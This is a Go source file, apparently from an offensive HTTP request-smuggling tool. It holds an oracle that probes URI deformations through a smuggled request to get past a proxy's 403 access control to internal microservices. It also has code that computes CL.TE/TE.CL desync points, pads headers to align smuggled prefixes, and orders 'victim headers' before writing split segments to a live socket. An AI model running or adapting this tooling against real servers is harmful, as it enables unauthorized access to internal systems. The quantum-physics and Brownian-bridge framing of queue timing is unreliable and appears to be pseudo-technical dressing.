// InternalACLResponse is one status/body pair returned by the injected ACL
// transport. Only value-free structure is compared, never volatile tokens.
type InternalACLResponse struct {
	Status int
	Body   []byte
}

// InternalACLProbe sends one rendered deformation inside the already confirmed
// smuggled primitive and returns the response observed by that capsule.
type InternalACLProbe func(URIDeformation) (InternalACLResponse, error)

// InternalACLOracle distinguishes a real internal microservice response from
// the default 403/404 balancer page with BDMScore and JSDTokens. Status is only
// a small tie-breaker: a masked 200 or 404 is still caught by its body.
type InternalACLOracle struct {
	Lattice   *URIDeformationLattice
	Baseline  InternalACLResponse
	Probe     InternalACLProbe
	Threshold float64
}

// ACLBypass is the first deformation that moved the response off the baseline.
type ACLBypass struct {
	Deformation URIDeformation
	Status      int
	Score       float64
	BDMShift    float64
	JSD         float64
}

func defaultACLBaseline() InternalACLResponse {
	return InternalACLResponse{
		Status: 403,
		Body:   []byte("HTTP/1.1 403 Forbidden\r\nContent-Type: text/html\r\n\r\n<html><body>Forbidden</body></html>"),
	}
}

// Evaluate walks the deformation lattice and reports the strongest bypass. It
// never dials: the caller-supplied Probe owns all traffic.
func (o *InternalACLOracle) Evaluate() (*ACLBypass, error) {
	if o == nil || o.Lattice == nil || o.Probe == nil {
		return nil, fmt.Errorf("probe: ACL oracle needs a lattice and a probe callback")
	}
	baseline := o.Baseline
	if baseline.Status == 0 {
		baseline.Status = 403
	}
	if len(baseline.Body) == 0 {
		baseline.Body = defaultACLBaseline().Body
	}
	threshold := o.Threshold
	if threshold <= 0 {
		threshold = 0.12
	}
	baseBDM := omnislash.BDMScore(baseline.Body)
	var best *ACLBypass
	var lastErr error
	for _, deformation := range o.Lattice.Build() {
		response, err := o.Probe(deformation)
		if err != nil {
			lastErr = err
			continue
		}
		bdmShift := math.Abs(omnislash.BDMScore(response.Body) - baseBDM)
		jsd := omnislash.JSDTokens(baseline.Body, response.Body)
		statusShift := 0.0
		if response.Status != baseline.Status && response.Status != 404 {
			statusShift = 0.05
		}
		score := 0.5*bdmShift + 0.5*jsd + statusShift
		if score <= threshold || bdmShift < 0.01 || jsd < 0.02 {
			continue
		}
		if best == nil || score > best.Score {
			best = &ACLBypass{Deformation: deformation, Status: response.Status,
				Score: score, BDMShift: bdmShift, JSD: jsd}
		}
	}
	if best == nil && lastErr != nil {
		return nil, lastErr
	}
	return best, nil
}

func (p *SmuggleChainProbe) escalateACL(target Target) (*ACLBypass, error) {
	routes := append([]string(nil), p.ACLRoutes...)
	if len(routes) == 0 {
		routes = []string{target.RequestPath()}
	}
	oracle := &InternalACLOracle{
		Lattice:  &URIDeformationLattice{Routes: routes, InternalHosts: p.InternalHosts},
		Baseline: InternalACLResponse{Status: 403, Body: p.ACLBaseline},
		Probe:    p.ACLProbe,
	}
	return oracle.Evaluate()
}

// BrownianBridgeSync schedules the two own-capsule requests through different
// proxy paths. The delivery offset is a controlled Brownian bridge
// B(t) = W(t) - (t/T)W(T), re-pinned at the Koopman resonance omega_k, so both
// packets land in one keep-alive worker with minimum local variance.
type BrownianBridgeSync struct {
	Omega   float64
	Horizon time.Duration
	Steps   int
	Seed    int64
}

// BridgeSyncPlan is the computed schedule. DelayB is offset by the anti-phase
// of the dominant buffer mode and wrapped inside the horizon.
type BridgeSyncPlan struct {
	DelayA   time.Duration
	DelayB   time.Duration
	Variance float64
	Endpoint float64
	Omega    float64
	Path     []float64
}

// NewBrownianBridgeSync binds a Koopman resonance to an isolated queue window.
func NewBrownianBridgeSync(omega float64, horizon time.Duration, seed int64) *BrownianBridgeSync {
	return &BrownianBridgeSync{Omega: omega, Horizon: horizon, Seed: seed}
}

// CapsuleTags returns two fresh, role-prefixed isolation markers. Every queue
// test must use these tags: no other capsule can address the same requests.
func (b *BrownianBridgeSync) CapsuleTags() (string, string) {
	return "A_" + CacheBuster(), "B_" + CacheBuster()
}

func validCapsuleTag(tag, role string) bool {
	if len(tag) != 18 || !strings.HasPrefix(tag, role+"_") {
		return false
	}
	_, err := hex.DecodeString(tag[2:])
	return err == nil
}

// IsolateTagPath forces exactly one ?_omni_tag=<tag> parameter, replacing any
// stale marker so a queue test cannot leak into another capsule's stream.
func IsolateTagPath(path, tag string) string {
	if path == "" {
		path = "/"
	}
	parts := strings.SplitN(path, "?", 2)
	if len(parts) == 1 {
		return path + "?_omni_tag=" + tag
	}
	segments := strings.Split(parts[1], "&")
	kept := segments[:0]
	for _, segment := range segments {
		if strings.HasPrefix(segment, "_omni_tag=") {
			continue
		}
		kept = append(kept, segment)
	}
	kept = append(kept, "_omni_tag="+tag)
	return parts[0] + "?" + strings.Join(kept, "&")
}

// Plan simulates the bridge and returns the lowest-variance alignment point.
// The RNG is local and deterministic for a seed: this is a scheduling model,
// not a source of transport traffic.
func (b *BrownianBridgeSync) Plan() BridgeSyncPlan {
	steps := b.Steps
	if steps < 8 {
		steps = 256
	}
	horizon := b.Horizon
	if horizon <= 0 {
		horizon = 500 * time.Millisecond
	}
	omega := b.Omega
	rng := rand.New(rand.NewSource(b.Seed))
	path := make([]float64, steps+1)
	scale := 1 / math.Sqrt(float64(steps))
	running := 0.0
	for i := 1; i <= steps; i++ {
		running += rng.NormFloat64() * scale
		path[i] = running
	}
	end := path[steps]
	for i := range path {
		path[i] -= float64(i) / float64(steps) * end
	}

	// Control term at omega_k, re-pinned so B(0)=B(T)=0 exactly.
	controlEnd := 0.0
	if omega != 0 {
		controlEnd = 0.25 * math.Sin(omega*horizon.Seconds())
	}
	for i := range path {
		t := float64(i) / float64(steps) * horizon.Seconds()
		control := 0.0
		if omega != 0 {
			control = 0.25 * math.Sin(omega*t)
		}
		control -= float64(i) / float64(steps) * controlEnd
		path[i] += control
	}
	path[0] = 0

	window := steps / 16
	if window < 4 {
		window = 4
	}
	bestIndex, bestVariance := window, math.Inf(1)
	for i := window; i <= steps-window; i++ {
		mean := 0.0
		for j := i - window; j <= i+window; j++ {
			mean += path[j]
		}
		mean /= float64(2*window + 1)
		variance := 0.0
		for j := i - window; j <= i+window; j++ {
			delta := path[j] - mean
			variance += delta * delta
		}
		variance /= float64(2*window + 1)
		if variance < bestVariance {
			bestVariance, bestIndex = variance, i
		}
	}

	delayA := time.Duration(float64(bestIndex) * float64(horizon) / float64(steps))
	offset := (KoopmanDMD{DominantOmega: omega}).AntiPhaseOffset()
	if offset > horizon {
		offset %= horizon
	}
	delayB := delayA + offset
	if delayB >= horizon {
		delayB -= horizon
	}
	return BridgeSyncPlan{
		DelayA: delayA, DelayB: delayB, Variance: bestVariance,
		Endpoint: path[steps], Omega: omega, Path: path,
	}
}

// BellSample is one ±1 measurement. SettingA selects a (0) or a' (1), the
// smuggled-prefix phase; SettingB selects b (0) or b' (1), the UserB marker.
type BellSample struct {
	SettingA int
	SettingB int
	OutcomeA float64
	OutcomeB float64
}

// QueueBellProbe returns CHSH samples for two isolated capsules. It owns the
// transport; only the schedule and generated tags are passed in.
type QueueBellProbe func(BridgeSyncPlan, string, string) ([]BellSample, error)

// BellQueueCorrelator evaluates E(a,b), E(a,b'), E(a',b), E(a',b') and the
// CHSH combination. A violation beyond 2.0 with a 2-sigma noise margin is a
// deterministic response-queue coupling, not a network-delay coincidence.
type BellQueueCorrelator struct {
	Samples     []BellSample
	TagA        string
	TagB        string
	Threshold   float64
	MarginSigma float64
	MinSamples  int
}

type bellStats struct {
	s            float64
	expectations [2][2]float64
	counts       [2][2]int
}

func bellOutcome(value float64) (float64, error) {
	if math.IsNaN(value) || math.Abs(math.Abs(value)-1) > 1e-9 {
		return 0, fmt.Errorf("probe: CHSH outcome %.3f is not ±1", value)
	}
	if value < 0 {
		return -1, nil
	}
	return 1, nil
}

func (c *BellQueueCorrelator) stats() (bellStats, error) {
	if c == nil {
		return bellStats{}, fmt.Errorf("probe: nil Bell correlator")
	}
	var stats bellStats
	products := [2][2]float64{}
	for _, sample := range c.Samples {
		if sample.SettingA < 0 || sample.SettingA > 1 || sample.SettingB < 0 || sample.SettingB > 1 {
			return bellStats{}, fmt.Errorf("probe: CHSH settings must be 0 or 1")
		}
		a, err := bellOutcome(sample.OutcomeA)
		if err != nil {
			return bellStats{}, err
		}
		b, err := bellOutcome(sample.OutcomeB)
		if err != nil {
			return bellStats{}, err
		}
		stats.counts[sample.SettingA][sample.SettingB]++
		products[sample.SettingA][sample.SettingB] += a * b
	}
	minSamples := c.MinSamples
	if minSamples <= 0 {
		minSamples = 8
	}
	for a := 0; a < 2; a++ {
		for b := 0; b < 2; b++ {
			if stats.counts[a][b] < minSamples {
				return bellStats{}, fmt.Errorf("probe: CHSH setting (%d,%d) has %d samples, want %d",
					a, b, stats.counts[a][b], minSamples)
			}
			stats.expectations[a][b] = products[a][b] / float64(stats.counts[a][b])
		}
	}
	stats.s = math.Abs(stats.expectations[0][0] - stats.expectations[0][1] +
		stats.expectations[1][0] + stats.expectations[1][1])
	return stats, nil
}

// CHSH returns |E(a,b) - E(a,b') + E(a',b) + E(a',b')|.
func (c *BellQueueCorrelator) CHSH() (float64, error) {
	stats, err := c.stats()
	if err != nil {
		return 0, err
	}
	return stats.s, nil
}

// Violates additionally checks capsule isolation and the finite-sample noise
// margin. It refuses to accuse a queue without both guards.
func (c *BellQueueCorrelator) Violates() (bool, float64, float64, error) {
	stats, err := c.stats()
	if err != nil {
		return false, 0, 0, err
	}
	if !validCapsuleTag(c.TagA, "A") || !validCapsuleTag(c.TagB, "B") {
		return false, stats.s, 0, fmt.Errorf("probe: queue correlation requires own A_/B_ capsule tags")
	}
	variance := 0.0
	minCount := -1
	for a := 0; a < 2; a++ {
		for b := 0; b < 2; b++ {
			value := 1 - stats.expectations[a][b]*stats.expectations[a][b]
			if value > 0 {
				variance += value
			}
			if minCount < 0 || stats.counts[a][b] < minCount {
				minCount = stats.counts[a][b]
			}
		}
	}
	sigma := math.Sqrt(variance / float64(minCount))
	marginSigma := c.MarginSigma
	if marginSigma <= 0 {
		marginSigma = 2
	}
	required := marginSigma * sigma
	threshold := c.Threshold
	if threshold <= 0 {
		threshold = 2
	}
	return stats.s > threshold && stats.s-threshold > required, stats.s, required, nil
}

// QueuePhaseOutcome is the UserA measurement: the sign of the smuggled-prefix
// phase relative to the Brownian-bridge midpoint.
func QueuePhaseOutcome(phase float64) float64 {
	if phase < 0 {
		return -1
	}
	return 1
}

// QueueSignatureOutcome is the UserB measurement: the marker is counted only
// when it also carries an MDL/BDM shift away from the clean baseline.
func QueueSignatureOutcome(body []byte, marker string, baselineBDM float64) float64 {
	if strings.Contains(string(body), marker) && math.Abs(omnislash.BDMScore(body)-baselineBDM) > 0.01 {
		return 1
	}
	return -1
}

// StubbornAction is one step of a multi-step request plan. Header steps carry
// the lower-cased header name; pause steps carry their timing bucket. Steps
// marked sensitive by the filter are stubborn: they act as partial-order
// barriers because reordering them changes the parser/buffer state.
type StubbornAction struct {
	Kind  string
	Key   string
	Index int
}

// StubbornSetFilter reduces commuting permutations of a request plan to one
// canonical representative. Independent ordinary headers and idle pauses
// commute, so enumerating their orders wastes proxy budget without testing a
// new state; framing/host/connection steps do not commute.
type StubbornSetFilter struct {
	sensitive map[string]bool
}

func NewStubbornSetFilter(sensitive ...string) *StubbornSetFilter {
	f := &StubbornSetFilter{sensitive: make(map[string]bool, len(sensitive))}
	for _, key := range sensitive {
		f.sensitive[strings.ToLower(key)] = true
	}
	return f
}

func (f *StubbornSetFilter) isStubborn(action StubbornAction) bool {
	if f == nil {
		return false
	}
	return f.sensitive[strings.ToLower(action.Key)]
}

// CanonicalActions sorts every maximal run of commuting actions by key and
// original index, leaving stubborn barriers in place.
func (f *StubbornSetFilter) CanonicalActions(actions []StubbornAction) []StubbornAction {
	out := append([]StubbornAction(nil), actions...)
	for start := 0; start < len(out); {
		if f.isStubborn(out[start]) {
			start++
			continue
		}
		end := start
		for end < len(out) && !f.isStubborn(out[end]) {
			end++
		}
		run := out[start:end]
		sort.SliceStable(run, func(i, j int) bool {
			if run[i].Key != run[j].Key {
				return run[i].Key < run[j].Key
			}
			return run[i].Index < run[j].Index
		})
		copy(out[start:end], run)
		start = end
	}
	return out
}

func (f *StubbornSetFilter) CanonicalKey(actions []StubbornAction) string {
	canonical := f.CanonicalActions(actions)
	parts := make([]string, 0, len(canonical))
	for _, action := range canonical {
		parts = append(parts, action.Kind+":"+action.Key)
	}
	return strings.Join(parts, "|")
}

// ReducePermutations enumerates at most limit plans and keeps one action
// sequence per stubborn equivalence class. limit is capped so the helper can
// never turn into a combinatorial flood.
func (f *StubbornSetFilter) ReducePermutations(actions []StubbornAction, limit int) [][]StubbornAction {
	if len(actions) <= 1 {
		return [][]StubbornAction{append([]StubbornAction(nil), actions...)}
	}
	if limit <= 0 || limit > 720 {
		limit = 720
	}
	ordered := append([]StubbornAction(nil), actions...)
	var generate func(int)
	seen := make(map[string]struct{})
	representatives := make([][]StubbornAction, 0, 8)
	generate = func(index int) {
		if len(representatives) >= limit {
			return
		}
		if index == len(ordered) {
			key := f.CanonicalKey(ordered)
			if _, ok := seen[key]; ok {
				return
			}
			seen[key] = struct{}{}
			representatives = append(representatives, f.CanonicalActions(ordered))
			return
		}
		for i := index; i < len(ordered); i++ {
			ordered[index], ordered[i] = ordered[i], ordered[index]
			generate(index + 1)
			ordered[index], ordered[i] = ordered[i], ordered[index]
		}
	}
	generate(0)
	return representatives
}

// stubbornVictimHeaders applies the stubborn-set reduction to optional victim
// headers. Fixed Host/framing headers stay in their original positions; only
// independent extras are canonicalized, so the wire plan is deterministic and
// equivalent orders are never retried.
func (p *SmuggleChainProbe) stubbornVictimHeaders() []rawhttp.Header {
	if p == nil || len(p.VictimHeaders) == 0 {
		return nil
	}
	filter := NewStubbornSetFilter("host", "content-length", "transfer-encoding", "connection")
	actions := make([]StubbornAction, 0, len(p.VictimHeaders))
	for i, header := range p.VictimHeaders {
		actions = append(actions, StubbornAction{Kind: "header", Key: header.Key, Index: i})
	}
	canonical := filter.CanonicalActions(actions)
	out := make([]rawhttp.Header, 0, len(canonical))
	for _, action := range canonical {
		out = append(out, p.VictimHeaders[action.Index])
	}
	return out
}

// alignPrefixToBuffer inserts an X-Pad header so that the complete header
// block (terminator included) is exactly PrefixTargetLength(capBytes) bytes.
// PadHeader owns the exact byte count; the CRLF before it ends the previous
// header, so no extra CRLF is introduced.
func alignPrefixToBuffer(payload []byte, capBytes int) []byte {
	at := bytes.Index(payload, []byte("\r\n\r\n"))
	if at < 0 {
		return payload
	}
	padLen := obfuscation.PrefixTargetLength(capBytes) - at - len("\r\n\r\n")
	pad, err := obfuscation.PadHeader(padLen)
	if err != nil {
		return payload
	}
	out := make([]byte, 0, len(payload)+padLen)
	out = append(out, payload[:at]...)
	out = append(out, '\r', '\n')
	out = append(out, pad[:len(pad)-len("\r\n")]...)
	out = append(out, payload[at:]...)
	return out
}

// defaultDesyncPivot picks the byte where the two framing views diverge: after
// the chunk-size line for TE.CL, and after the declared CL body for CL.TE.
func defaultDesyncPivot(payload []byte, variant SmuggleVariant) int {
	at := bytes.Index(payload, []byte("\r\n\r\n"))
	if at < 0 {
		return 0
	}
	body := payload[at+len("\r\n\r\n"):]
	if variant == VariantTECL {
		if end := bytes.Index(body, []byte("\r\n")); end >= 0 {
			return at + len("\r\n\r\n") + end + len("\r\n")
		}
		return 0
	}
	if end := bytes.LastIndex(body, []byte("0\r\n\r\n")); end >= 0 {
		return at + len("\r\n\r\n") + end + len("0\r\n\r\n")
	}
	return 0
}

// splitWriteRecorder delegates each split segment to the real socket while
// keeping the probe's byte-exact audit trail: one Exchange per net.Conn.Write.
type splitWriteRecorder struct {
	net.Conn
	e  *exec
	at time.Duration
}

func (c *splitWriteRecorder) Write(p []byte) (int, error) {
	raw := append([]byte(nil), p...)
	t0 := time.Now()
	n, err := c.Conn.Write(p)
	took := time.Since(t0)
	if n > 0 {
		c.e.seq++
		logged := n
		if logged > len(raw) {
			logged = len(raw)
		}
		c.e.res.addWrite(c.e.seq, raw[:logged], c.at, took)
		c.e.sink.record(raw[:logged])
	}
	return n, err
}

func (c *splitWriteRecorder) SetNoDelay(noDelay bool) error {
	if conn, ok := c.Conn.(interface{ SetNoDelay(bool) error }); ok {
		return conn.SetNoDelay(noDelay)
	}
	return nil
}

func (e *exec) writeSplit(payload []byte, writer *obfuscation.SplitRecordWriter) error {
	if err := e.ctx.Err(); err != nil {
		return err
	}
	_ = e.conn.SetWriteDeadline(e.deadline())
	return writer.WriteTo(&splitWriteRecorder{Conn: e.conn, e: e, at: time.Since(e.start)}, payload)
}
